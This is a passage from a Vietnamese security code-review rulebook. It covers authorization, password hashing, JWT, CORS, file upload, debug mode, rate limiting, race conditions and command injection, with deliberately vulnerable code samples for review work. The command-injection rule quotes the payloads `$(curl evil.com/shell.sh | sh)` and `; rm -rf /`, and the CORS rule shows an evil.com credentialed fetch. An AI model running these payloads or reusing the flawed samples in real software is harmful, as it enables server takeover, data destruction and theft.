  - Endpoint đã có finding CRITICAL/HIGH của rule khác (SQLi, SSRF…) mà vấn đề chỉ là thiếu auth → thiếu auth chỉ làm lỗi kia nặng hơn: ghi vào phần tóm tắt của finding chính, không tạo finding trùng. Ngược lại, nếu lỗi phân quyền *vẫn còn sau khi sửa lỗi kia* (quyền sở hữu xác định bằng trường người dùng tự đổi được như `display_name`/email chưa xác minh, so sánh theo tên thay vì id, tenant lấy từ body) → finding riêng.
  - Vấn đề kiểu "phiên không hết hạn", "cookie thiếu cờ" mà không chỉ ra được ai chiếm được gì → hardening note.
  - Thiếu cách ly tenant → dùng Rule 25, không tạo finding trùng ở rule này.
- **Dấu hiệu nhận biết:** route `/admin`, delete/update theo id người khác mà không thấy middleware/decorator auth trong chuỗi xử lý; GraphQL resolver và webhook thường bị bỏ sót kiểm quyền.
- **Kiểm chứng đường khai thác:**
  1. Liệt kê toàn bộ route; đọc từng handler: có kiểm đăng nhập không, có kiểm vai trò/quyền không, id tài nguyên lấy từ request có được đối chiếu với người gọi không (phần sở hữu chi tiết ở Rule 04).
  2. Nếu lập luận của mình chỉ có "có thể", "nên có" mà không nêu được kẻ tấn công lấy được dữ liệu/quyền gì cụ thể → hạ xuống hardening note.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.post('/api/admin/delete-user', async (req, res) => {
  await User.findByIdAndDelete(req.body.userId); // ai cũng gọi được
});
```

- **Xử lý gợi ý:** gắn middleware auth + kiểm vai trò ở tầng route group; kiểm sở hữu mọi lần truy cập tài nguyên; dùng thư viện policy (CASL, Pundit, casbin); viết test "người dùng không quyền gọi endpoint → 401/403" cho mọi endpoint nhạy cảm.

---

## Rule 13 — WEAK-PASSWORD-HASHING — Băm mật khẩu bằng thuật toán yếu

- **Ý định:** Mật khẩu lưu dạng rõ, hoặc băm bằng MD5/SHA1/SHA256 thô — khi cơ sở dữ liệu rò rỉ (sớm muộn cũng xảy ra), kẻ tấn công dùng bảng tra sẵn (rainbow table) và GPU bẻ khoá trong vài giây; người dùng hay dùng lại mật khẩu nên rò ở đây là rò cả email/ngân hàng của họ. Băm mật khẩu đúng chuẩn phải dùng thuật toán *chậm có chủ đích* kèm muối (salt — chuỗi ngẫu nhiên riêng từng người, trộn vào trước khi băm để mỗi mật khẩu phải bẻ riêng): bcrypt, argon2, scrypt.
- **Mức nghiêm trọng mặc định:** CRITICAL khi: lưu mật khẩu dạng rõ (so sánh `==` trực tiếp); băm MD5/SHA1/SHA256/SHA512 thô không muối; tự chế `sha256(salt + password)` (vẫn nhanh, GPU bẻ được); muối cứng dùng chung mọi người dùng; bcrypt cost quá thấp (4 — nên ≥ 10). Hạ HIGH khi: bcrypt cost 8–9; PBKDF2 số vòng lặp < 100k (chuẩn hiện nay ≥ 600k); SHA256 kèm HMAC + muối riêng từng người (đỡ hơn nhưng vẫn dưới argon2).
- **Dấu hiệu nhận biết:**
  - Hàm băm nhanh cạnh biến mật khẩu: `crypto.createHash('md5'|'sha1'|'sha256')`, `hashlib.md5/sha256(`, `md5(`/`sha1(` (PHP), `Digest::MD5` (Ruby), `md5.Sum/sha256.Sum` (Go).
  - So sánh/lưu trực tiếp: `password == ...`, `.password = req.body.password`.
  - Dạng an toàn (không flag): `bcrypt.hash/compare`, `argon2.hash/verify`, `crypto.scrypt`, `werkzeug.security.generate_password_hash`, `password_hash(..., PASSWORD_DEFAULT/ARGON2ID)` (PHP).
- **Kiểm chứng đường khai thác:**
  1. Đọc cả luồng đăng ký **và** đăng nhập để xác nhận hàm băm đó thật sự xử lý mật khẩu (tránh báo nhầm khi MD5 dùng cho việc khác như kiểm toàn vẹn file).
  2. Kiểm luôn luồng đặt lại mật khẩu — hay gặp lệch: đăng ký dùng bcrypt nhưng đặt lại mật khẩu lưu dạng rõ.
  3. Kiểm cost/số vòng lặp thực tế trong code, không chỉ tên thuật toán.
- **Ví dụ mẫu lỗi (Node):**

```javascript
const hash = crypto.createHash('md5').update(req.body.password).digest('hex');
await db.users.insert({ email, password: hash });
```

- **Xử lý gợi ý:** chuyển sang bcrypt (cost ~12) hoặc argon2 với tham số đủ chậm (~250ms/lần trên server thật); di trú dần — khi người dùng đăng nhập lần tới, băm lại bằng thuật toán mới rồi cập nhật, không cần ép đặt lại mật khẩu toàn bộ; muối riêng từng người do thư viện tự sinh kèm trong chuỗi băm.

## Rule 14 — JWT-NONE-ALGORITHM — Token JWT không kiểm chữ ký / secret yếu

- **Ý định:** JWT (JSON Web Token — thẻ đăng nhập dạng chuỗi ký số) cho phép thuật toán `none` nghĩa là *không cần chữ ký*; nếu server chấp nhận, kẻ tấn công tự chế token `{"user_id": 1, "role": "admin"}` là mạo danh bất kỳ ai. Biến thể khác: secret ký quá yếu (`"secret"`, `"changeme"`) bị vét cạn ngoại tuyến trong vài giây, và tấn công nhầm thuật toán (algorithm confusion — server ký bất đối xứng RS256 nhưng kẻ tấn công dùng khoá công khai làm secret HMAC của HS256).
- **Mức nghiêm trọng mặc định:** CRITICAL khi: verify chấp nhận `none` (có trong danh sách `algorithms` hoặc thư viện mặc định cho phép khi không khai báo); dùng `jwt.decode` (chỉ đọc, **không** kiểm chữ ký) để quyết định quyền; secret ghi cứng/yếu/ngắn < 32 byte; biến môi trường có giá trị mặc định yếu (`JWT_SECRET = os.environ.get("JWT_SECRET", "secret")`); server chấp nhận cả HS lẫn RS với cùng khoá. Hạ HIGH khi secret đủ dài nhưng vẫn thuộc từ điển, dùng HS256 xuyên nhiều dịch vụ (nên bất đối xứng), hoặc token không có hạn dùng (`exp`).
- **Dấu hiệu nhận biết:**
  - `jwt.verify(` không truyền `algorithms`; `algorithms: [..., 'none']`; `jwt.decode(` dùng cho xác thực; Python: `verify=False`, `options={"verify_signature": False}`; Go: hàm trả khoá cho `jwt.Parse` không kiểm loại thuật toán ký.
  - Secret: chuỗi ký tự đọc được/ngắn gán cạnh `JWT_SECRET`, hoặc fallback `|| "secret"` / `, "secret")`.
- **Kiểm chứng đường khai thác:**
  1. Đọc mọi điểm verify/sign: danh sách thuật toán có khai báo tường minh và có chứa `none` không.
  2. Truy nguồn secret: env (mặc định là gì) hay ghi cứng; độ dài/entropy.
  3. Kiểm claim: có bắt buộc `exp`/`iat` không; có kiểm `aud`/`iss` không.
  4. Kiểm khả năng nhầm thuật toán: khoá verify dùng chung cho cả HS và RS không.
- **Ví dụ mẫu lỗi (Python):**

```python
payload = jwt.decode(token, options={"verify_signature": False})  # tin payload chưa kiểm
JWT_SECRET = os.environ.get('JWT_SECRET', 'secret')  # mặc định yếu
```

- **Xử lý gợi ý:** luôn khai báo tường minh một thuật toán (`algorithms: ['HS256']`); secret sinh ngẫu nhiên ≥ 256 bit, để trong env/secret manager; nhiều dịch vụ cùng verify thì dùng RS256/ES256 (khoá riêng chỉ ở dịch vụ cấp token); đặt hạn dùng ngắn + refresh token; không bao giờ dùng `decode` cho quyết định quyền.

## Rule 15 — CORS-MISCONFIG — Cấu hình CORS mở quá rộng

- **Ý định:** CORS (Cross-Origin Resource Sharing — cơ chế trình duyệt cho phép trang ở domain này đọc response của API ở domain khác) cấu hình sai khiến trang độc đọc được dữ liệu API dưới danh nghĩa người dùng đã đăng nhập. Combo chết người: cho phép mọi origin (hoặc phản chiếu origin người gọi gửi lên) **kèm** `Allow-Credentials: true` — trang `evil.com` chạy `fetch('https://api.com/me', {credentials:'include'})` là đọc được hồ sơ nạn nhân.
- **Mức nghiêm trọng mặc định:** HIGH khi: `Access-Control-Allow-Origin: *` kết hợp request có credential (nhiều framework tự phản chiếu origin để "né" việc trình duyệt chặn combo này — vẫn tính); phản chiếu `Origin` header về kèm credentials; whitelist regex yếu kiểu `/.*example\.com.*/` (khớp cả `evil-example.com.attacker.com`); Express `cors({ origin: true, credentials: true })`; chấp nhận origin `null`. Hạ MEDIUM khi `*` nhưng không credentials và API không trả dữ liệu nhạy cảm, hoặc whitelist cố định còn lẫn domain test (`localhost`, ngrok) trên môi trường thật.
- **Dấu hiệu nhận biết:**
  - `cors({ origin: true })`, `origin: "*"` kèm `credentials: true`; gán header thủ công `Access-Control-Allow-Origin = req.headers.origin`.
  - Django: `CORS_ALLOW_ALL_ORIGINS = True`, `CORS_ALLOW_CREDENTIALS = True`, regex trong `CORS_ALLOWED_ORIGIN_REGEXES` thiếu neo. FastAPI: `allow_origins=["*"]` + `allow_credentials=True`.
- **Kiểm chứng đường khai thác:**
  1. Xác định ba yếu tố: origin là cố định/`*`/phản chiếu; credentials có bật không; API có endpoint xác thực bằng cookie/token không. Ba yếu tố cùng xấu mới là HIGH.
  2. Nếu dùng regex whitelist: kiểm có neo đầu/cuối (`^https://...\.example\.com$`) không — thiếu neo là lọt domain tấn công.
  3. Lưu ý rủi ro subdomain: whitelist `*.example.com` thì chỉ cần XSS trên một subdomain là chiếm được phiên API.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.use(cors({ origin: true, credentials: true })); // phản chiếu mọi origin + cho gửi cookie
```

- **Dạng an toàn:** danh sách origin cố định khớp tuyệt đối + credentials; hoặc `*` thuần cho API công khai không credential.
- **Xử lý gợi ý:** whitelist origin cụ thể đọc từ env; không bao giờ combo `*`/phản chiếu + credentials; regex phải neo hai đầu; giảm thời gian cache preflight.

---

## Rule 16 — UNRESTRICTED-FILE-UPLOAD — Tải tệp lên không kiểm soát

- **Ý định:** Endpoint nhận file mà không kiểm loại/nội dung/nơi lưu — kẻ tấn công tải `shell.php` vào thư mục web rồi mở URL của nó để chạy mã trên server (RCE), hoặc tải SVG/HTML chứa script gây XSS cho người xem sau, hoặc file khổng lồ làm đầy ổ đĩa.
- **Mức nghiêm trọng mặc định:** CRITICAL khi: không kiểm phần mở rộng lẫn loại nội dung; file lưu trong thư mục được serve trực tiếp (webroot: `/public`, `/static`, `/uploads`) và server thực thi được mã ở đó (PHP/JSP…); giữ nguyên tên file từ client (kéo theo path traversal); không giới hạn kích thước. Hạ HIGH khi có kiểm phần mở rộng nhưng chỉ dựa trên tên file client gửi (dễ giả), hoặc file lưu trong thư mục tĩnh nhưng server không thực thi mã (vẫn còn XSS qua SVG/HTML).
- **Dấu hiệu nhận biết:**
  - Handler upload (multer/formidable, `request.FILES`, `$_FILES` + `move_uploaded_file`) mà không thấy: whitelist phần mở rộng, kiểm magic bytes (chữ ký đầu file — vài byte đầu xác định định dạng thật, không giả được bằng đổi tên), đổi tên ngẫu nhiên, giới hạn size.
  - Flask: không dùng `secure_filename`; Django: `FileField` không validator.
- **Kiểm chứng đường khai thác:**
  1. Đọc handler trọn: kiểm đủ bốn lớp — phần mở rộng (whitelist, không phải blacklist), loại nội dung (đừng tin header client gửi; kiểm magic bytes), tên file (client giữ hay server sinh), nơi lưu (trong/ngoài webroot, có được serve lại công khai không).
  2. Xác định ngữ cảnh thực thi của server tại thư mục lưu: PHP/Apache thực thi mọi `.php`; Node serve tĩnh thì không thực thi nhưng SVG vẫn chứa script được.
- **Ví dụ mẫu lỗi (PHP):**

```php
$target = "uploads/" . basename($_FILES["file"]["name"]);
move_uploaded_file($_FILES["file"]["tmp_name"], $target); // tải shell.php lên là chạy được
```

- **Xử lý gợi ý:** whitelist phần mở rộng + kiểm magic bytes; đổi tên file thành UUID, lưu metadata tên gốc riêng; lưu ngoài webroot và serve qua controller có kiểm quyền hoặc URL ký; giới hạn kích thước ở middleware; cân nhắc quét virus nếu file cho công chúng tải; tắt thực thi mã trong thư mục uploads ở cấu hình server.

## Rule 17 — VERBOSE-ERROR-DEBUG-MODE — Lộ chi tiết lỗi / bật debug trên môi trường thật

- **Ý định:** Chế độ debug hoặc response lỗi chi tiết để lộ đường dẫn file, câu SQL, phiên bản framework, biến môi trường, thậm chí secret — bản đồ miễn phí cho kẻ tấn công. Trường hợp tệ nhất: debugger của Flask/Werkzeug mở console chạy Python ngay trên trình duyệt (RCE).
- **Mức nghiêm trọng mặc định:** HIGH khi ở môi trường thật: Django `DEBUG=True`; Flask `app.run(debug=True)`/bật Werkzeug debugger; handler lỗi trả `err.stack`/toàn bộ đối tượng lỗi về response; Spring `server.error.include-stacktrace=always`; ASP.NET tắt customErrors; Next.js `productionBrowserSourceMaps: true` (lộ mã nguồn gốc cho mọi người). Hạ MEDIUM khi debug chỉ bật qua env với mặc định an toàn, hoặc stack trace chỉ vào log server (phải chắc log không công khai).
- **Dấu hiệu nhận biết:**
  - `DEBUG = True` ghi cứng; `app.run(... debug=True)`; `use_debugger=True`; `res.json({ error: err.stack })` và các biến thể trả `err` nguyên vẹn; config build bật source map cho bản production.
- **Kiểm chứng đường khai thác:**
  1. Đọc config theo ngữ cảnh môi trường: debug lấy từ env có mặc định tắt không, hay ghi cứng bật.
  2. Truy handler lỗi toàn cục: response thật chứa gì — thông điệp chung chung hay stack/SQL/tham số request.
  3. Kiểm source map có bị deploy công khai không.
- **Ví dụ mẫu lỗi (Django):**

```python
# settings.py chạy thật
DEBUG = True
ALLOWED_HOSTS = ['*']  # mọi lỗi đều dựng trang debug chứa cả settings + env
```

- **Xử lý gợi ý:** tắt debug trên môi trường thật, tách file env dev/prod; handler lỗi trả thông điệp chung + mã request để đối chiếu log; log chi tiết vào hệ thống log/Sentry phía server; tắt source map công khai (cần thì chỉ tải lên dịch vụ theo dõi lỗi).

## Rule 18 — MISSING-RATE-LIMIT — Thiếu giới hạn tần suất ở endpoint tốn tiền/spam/vét mã

- **Ý định:** Endpoint mà mỗi lần gọi đều làm hệ thống *tốn tiền thật hoặc tấn công được người khác* nhưng không có rate limit (giới hạn tần suất gọi) — kẻ tấn công viết script gọi hàng nghìn lần: đốt hoá đơn API AI/SMS, spam nạn nhân, vét cạn mã bí mật. Rule này chỉ nhắm **4 nhóm**: (1) gọi AI/API trả phí theo request (LLM, sinh ảnh, dịch, SMS gateway); (2) gửi email/SMS/thông báo tới địa chỉ người dùng nhập (đặt lại mật khẩu, OTP, magic link, mời bạn); (3) sinh/kiểm mã bí mật không gian nhỏ (OTP, coupon, mã mời, token đặt lại); (4) tạo giao dịch tài chính (tạo đơn, rút tiền, đổi điểm).
- **Mức nghiêm trọng mặc định:** HIGH khi endpoint công khai (không cần đăng nhập hoặc đăng ký tự do) thuộc 1 trong 4 nhóm và không có limiter/cooldown (thời gian chờ bắt buộc giữa hai lần gửi)/captcha. MEDIUM khi: đã có limit nhưng quá lỏng so với chi phí (100 lần/phút cho endpoint AI vẫn đốt tiền), limit chỉ theo IP cho endpoint gửi mail/OTP (đổi proxy là qua — cần thêm theo tài khoản/email), endpoint thuộc 4 nhóm nhưng đã yêu cầu đăng nhập và thiệt hại vừa.
- **Khi nào KHÔNG tạo finding — chỉ ghi hardening note (phần quan trọng nhất của rule):**
  - Endpoint đã có finding CRITICAL/HIGH của rule khác (SQLi, SSRF, command injection…): chiếm được máy/DB rồi thì thiếu rate limit không còn ý nghĩa — ghi "thêm rate limit" vào gợi ý sửa của finding chính nếu muốn.
  - Endpoint chỉ tốn CPU/DB chứ không tốn tiền theo request và không tấn công được ai: search không LIMIT, export CSV, render PDF, resize ảnh, gọi HTTP tới host nội bộ/allowlist. Đó là bài toán hiệu năng/DoS chung.
  - Endpoint đã đăng nhập, thuộc 4 nhóm, nhưng chi phí mỗi request nhỏ (người dùng gửi 1 email cho chính mình).
  - Không xác định được endpoint có công khai hay không (chỉ thấy hàm service, không thấy route).
  - Cả repo không có endpoint nào thuộc 4 nhóm → không ghi gì cả.
  - Tự kiểm: nếu lập luận kết luận "tác động thấp", "chỉ là DoS", "nên thêm cho chắc" → đó là hardening note, không phải finding.
- **Dấu hiệu nhận biết:** handler gọi sink tốn tiền (`openai.chat`, `anthropic.messages`, gửi mail/SMS, `stripe.charges`, kiểm `otp`/`coupon`/`invite`) mà không thấy limiter/cooldown/captcha đi kèm; không thấy biến `last_sent_at`/bộ đếm lần thử trong DB/Redis.
- **Kiểm chứng đường khai thác:**
  1. Liệt kê endpoint thuộc 4 nhóm qua sink; loại trước các trường hợp "không flag" ở trên.
  2. Kiểm limiter có thật và gắn đúng khoá: theo người dùng/email mới chặn được spam đích danh; chỉ theo IP thì hạ mức đánh giá.
  3. Ước lượng thiệt hại cụ thể: 1.000 request trong 1 phút thì ai mất gì (bao nhiêu tiền, ai bị spam, mã nào bị đoán ra). Không trả lời được cụ thể → hardening note.
  4. Lưu ý: đăng nhập không thay thế rate limit cho nhóm 1–2 — người dùng đã đăng nhập vẫn đốt tiền/spam được nếu chi phí mỗi request đủ lớn.
- **Ví dụ mẫu lỗi (Express):**

```javascript
// Endpoint AI công khai, không giới hạn — script gọi vòng lặp là đốt tiền theo giây
app.post('/api/chat', async (req, res) => {
  const result = await openai.chat.completions.create({
    model: 'gpt-4', messages: req.body.messages
  });
  res.json(result);
});
```

- **Xử lý gợi ý:** rate limit theo người dùng/email (không chỉ IP); cooldown phía backend cho gửi mail/OTP (ví dụ tối thiểu 60 giây/lần, 3–5 lần/giờ); khoá mã sau 5 lần thử sai + hết hạn 5–10 phút + huỷ mã cũ khi sinh mã mới; captcha cho endpoint gửi công khai; trần ngân sách cứng theo người dùng cho API trả phí kèm cảnh báo chi tiêu đột biến. Phân biệt Rule 06: đoán mật khẩu ở cổng đăng nhập là Rule 06; rule này là chi phí/spam/vét mã ở endpoint không phải login.

---

## Rule 19 — RACE-CONDITION — Đua nhau giữa kiểm tra và sử dụng (TOCTOU)

- **Ý định:** Mẫu code "đọc trạng thái → kiểm điều kiện → ghi trạng thái mới" có khe hở thời gian: hai request chạy song song cùng đọc giá trị cũ, cùng qua kiểm tra, cùng ghi — kết quả là trừ tiền hai lần nhưng số dư chỉ giảm một, bán quá số hàng tồn, dùng một coupon nhiều lần, vượt trần số lượng. TOCTOU = time-of-check to time-of-use (lệch giữa lúc kiểm tra và lúc dùng kết quả kiểm tra).
- **Mức nghiêm trọng mặc định:** HIGH khi mẫu đọc–sửa–ghi không có giao dịch/khoá xuất hiện ở: ví/tiền/thanh toán/rút tiền; trừ tồn kho; đổi coupon; trừ quota/credit; trần số lượng gắn với tiền hoặc bảo mật (số ghế trả phí, số thiết bị tin cậy, số lần dùng mã — mẫu "đếm rồi chèn": `COUNT` → so trần → `INSERT` không khoá); OTP/mã dùng một lần mà *so mã xong mới ghi lượt sai* (N request song song thử N mã trong cùng một nhịp, vượt trần khoá); kiểm quyền ở một giao dịch rồi ghi/xoá vô điều kiện ở giao dịch khác (giữa hai bước đối tượng đổi vai trò thì thao tác chạy trên trạng thái cũ). MEDIUM khi: đua trên bộ đếm không tiền (like/view); có khoá nhưng khoá không phủ hết đoạn quan trọng; khoá lạc quan (optimistic locking — ghi kèm số phiên bản, ai ghi sau bị từ chối) mà không thử lại; hai thao tác khoá nhiều bảng theo *thứ tự ngược nhau* gây deadlock (kẹt lẫn nhau, người dùng nhận lỗi 500); "tạo lười" (get-or-create) gặp lỗi trùng khoá duy nhất rồi đọc lại *trong cùng giao dịch* không thấy bản ghi (mức cô lập REPEATABLE READ) dẫn tới 404/rollback oan.
- **Khi nào KHÔNG tạo finding:** đã có chốt cuối ở tầng dữ liệu và code xử lý đúng — ràng buộc UNIQUE/CHECK, `UPDATE ... WHERE <điều kiện>` rồi kiểm số dòng bị ảnh hưởng, `INSERT ... ON CONFLICT`, tăng đếm nguyên tử (`SET x = x - 1`); khoá dòng (`FOR UPDATE`, advisory lock) bao trọn đọc–kiểm–ghi (mutex trong tiến trình chỉ đủ khi app chạy đúng một instance). "Có thể đua" mà không chỉ ra được *hai request nào, chen vào ở đâu, hệ quả gì* → hardening note. Lỗi lọt ngay cả khi gọi *tuần tự* (webhook gửi lại, chuyển trạng thái không kiểm nguồn) thuộc Rule 28 (file `rule-saas-ai.md`), không phải rule này; OTP không có trần lượt thử thuộc Rule 06 — có trần nhưng song song vượt được mới là rule này.
- **Dấu hiệu nhận biết:**
  - Hàm quanh `balance|wallet|credit|stock|inventory|quota|coupon|withdraw|transfer|redeem` có mẫu: đọc giá trị → `if` → gán lại giá trị tuyệt đối rồi lưu (`user.balance -= amount; user.save()`).
  - `COUNT(...)` đứng trước `INSERT/create` trong cùng hàm mà không khoá dòng cha/không ràng buộc duy nhất.
  - Biến đếm lượt thử OTP tăng *sau* khi so mã; hàm dạng `ensure.../getOrCreate/firstOrCreate`; xử lý lỗi trùng khoá (1062/23505/IntegrityError).
- **Kiểm chứng đường khai thác:**
  1. Đọc handler: có giao dịch bao quanh không; có `SELECT ... FOR UPDATE` hoặc điều kiện nằm ngay trong câu `UPDATE` không.
  2. Kiểm tính nguyên tử: `UPDATE wallet SET balance = balance - 50 WHERE user_id=? AND balance >= 50` là an toàn; đọc ra biến rồi ghi lại là không.
  3. Với trần số lượng: sau đếm có khoá dòng cha (tổ chức/gói) hoặc UNIQUE làm chốt cuối không.
  4. Với OTP: lượt thử được ghi *trước* hay sau khi so mã; ghi + đếm + khoá có chung một giao dịch khoá dòng theo tài khoản không.
  5. Với nhiều hàm cùng khoá ≥ 2 bảng: so thứ tự khoá giữa các hàm.
- **Ví dụ mẫu lỗi (Express):**

```javascript
app.post('/api/withdraw', async (req, res) => {
  const user = await User.findById(req.user.id);
  if (user.balance >= req.body.amount) {
    user.balance -= req.body.amount;
    await user.save(); // 2 request song song cùng thấy số dư cũ → rút 2 lần, trừ 1 lần
    await Payout.create({ userId: user.id, amount: req.body.amount });
  }
});
```

- **Xử lý gợi ý:** ưu tiên UPDATE nguyên tử kèm điều kiện + kiểm số dòng ảnh hưởng; hoặc giao dịch + `SELECT ... FOR UPDATE`; khoá lạc quan kèm thử lại; ràng buộc `CHECK (balance >= 0)` làm chốt cuối; khoá dòng cha trước khi đếm–chèn; OTP giữ lượt thử *trước* khi so mã trong cùng giao dịch; mọi hàm khoá nhiều bảng theo một thứ tự cố định; tạo lười: coi lỗi trùng là "đã có", cần đọc lại thì chạy lại toàn bộ thao tác ở giao dịch mới; khoá idempotency (mã chống trùng) cho thanh toán/rút tiền; ghi log kiểm toán mọi thay đổi số dư.

## Rule 21 — COMMAND-INJECTION — Tiêm nhiễm lệnh hệ điều hành

- **Ý định:** Dữ liệu người dùng chảy vào lệnh chạy qua shell (lớp thông dịch lệnh của hệ điều hành — bash/cmd) mà không tách bạch — kẻ tấn công thêm `; rm -rf /` hoặc `$(curl evil.com/shell.sh | sh)` vào tham số là chạy mã tùy ý trên server (RCE): chiếm máy, đọc biến môi trường chứa khoá, lấn sang mạng nội bộ.
- **Mức nghiêm trọng mặc định:** CRITICAL khi input L1 đi vào: `os.system`, `os.popen`, `subprocess` với `shell=True` (Python); `child_process.exec/execSync` (Node — khác `execFile`/`spawn` dạng mảng tham số); `system/exec/shell_exec/passthru`/backtick (PHP); `exec.Command("sh", "-c", ...)` (Go); nội suy biến vào `system` (Ruby); lệnh xây bằng f-string/template ghép tên file/URL của người dùng. Hạ HIGH khi: đã escape (`shlex.quote`, `escapeshellarg`) nhưng dùng sai (escape rồi vẫn nhúng tay vào chuỗi shell), input qua whitelist ký tự chặt trước, hoặc công cụ CLI nội bộ không lộ ra internet.
- **Dấu hiệu nhận biết:**
  - Python: `os.system(`, `os.popen(`, `subprocess.(run|call|Popen|check_output)... shell=True`. Node: `.exec(`, `.execSync(`, `shelljs.exec`. PHP: `shell_exec(`, `passthru(`, backtick chứa biến. Go: `exec.Command("sh"|"bash", "-c")`. Java: `Runtime.getRuntime().exec(String)` (dạng mảng tham số thì an toàn), `ProcessBuilder("sh", "-c")`.
- **Kiểm chứng đường khai thác:**
  1. Đọc từng điểm gọi: lệnh là *một chuỗi qua shell* hay *danh sách tham số* (argv — chương trình nhận từng tham số riêng, shell không phân tích ký tự đặc biệt nên an toàn hơn hẳn).
  2. Truy nguồn từng đoạn ghép vào lệnh: từ request/file upload/DB có gốc người dùng → L1.
  3. `subprocess.run(["cmd", arg])` không `shell=True` là an toàn với arg từ người dùng; ngược lại chuỗi lệnh có biến là CRITICAL.
- **Ví dụ mẫu lỗi (Python):**

```python
fname = request.args.get('file')
os.system(f"convert /tmp/{fname} /out/{fname}.png")
# ?file=a; rm -rf /
```

- **Xử lý gợi ý:** bỏ shell, dùng dạng danh sách tham số (`subprocess.run(["convert", f, out])`, `execFile('ping', ['-c','4', host])`); buộc phải qua shell mới escape đúng chuẩn (`shlex.quote`/`escapeshellarg`) và whitelist input; tên file chỉ lấy phần tên cuối (`basename`) và kiểm `..`; ưu tiên thư viện thay vì gọi lệnh ngoài (xử lý ảnh bằng Pillow/Sharp thay vì `convert`); chạy tiến trình bằng tài khoản ít quyền; ghi log mọi lần thực thi lệnh.

## Nguyên tắc từ Rule 20 — OUTDATED-DEPENDENCY (chỉ giữ nguyên tắc, không mang nguyên rule)

Rule gốc 20 xếp tầng B trong bản lọc: bản thân nó suy đoán lỗ hổng theo *tuổi* phiên bản thư viện — mang nguyên rule sẽ sinh finding nhiễu kiểu "thư viện cũ = nguy hiểm" mà không có bằng chứng. Chỉ giữ lại đúng một nguyên tắc:

> **Không kết luận một phụ thuộc có lỗ hổng khi chưa tra cứu.** "Phiên bản cũ" không phải bằng chứng. Muốn kết luận về CVE (mã định danh lỗ hổng công khai) của một phiên bản cụ thể thì phải tra cứu thật — đường tra qua OSV.dev là tuỳ chọn tường minh, xem mục "Tra CVE thật (tuỳ chọn)" trong SKILL.md và `phuong-phap.md`. Khi chưa tra cứu: không tạo finding theo rule 20, tối đa ghi nhận xét trung tính về việc phiên bản đã lâu chưa cập nhật nếu thật sự liên quan.

## Cơ chế mở — OTHER-CWE-<n>

Khi phát hiện một lỗi **có đường khai thác cụ thể** nhưng không khớp rule nào trong bộ này (kể cả overlay ngôn ngữ và nhóm SaaS/AI ở `rule-saas-ai.md`), vẫn tạo finding với mã định danh dạng `OTHER-CWE-<n>`, trong đó `<n>` là số hiệu CWE (Common Weakness Enumeration — danh mục chuẩn quốc tế phân loại loại điểm yếu phần mềm) mô tả đúng loại lỗi nhất. Finding OTHER-CWE tính vào kết luận và mức nghiêm trọng như mọi finding khác — cơ chế này tồn tại để rà soát viên không bỏ qua lỗi lạ, đồng thời không ép lỗi lạ vào rule gần giống (ép sai rule làm sai cả hướng sửa lẫn mức nghiêm trọng). Ngược lại, nếu chưa chỉ ra được đường khai thác thì dù lạ đến đâu cũng chỉ là hardening note, không dùng OTHER-CWE để lách kỷ luật finding.
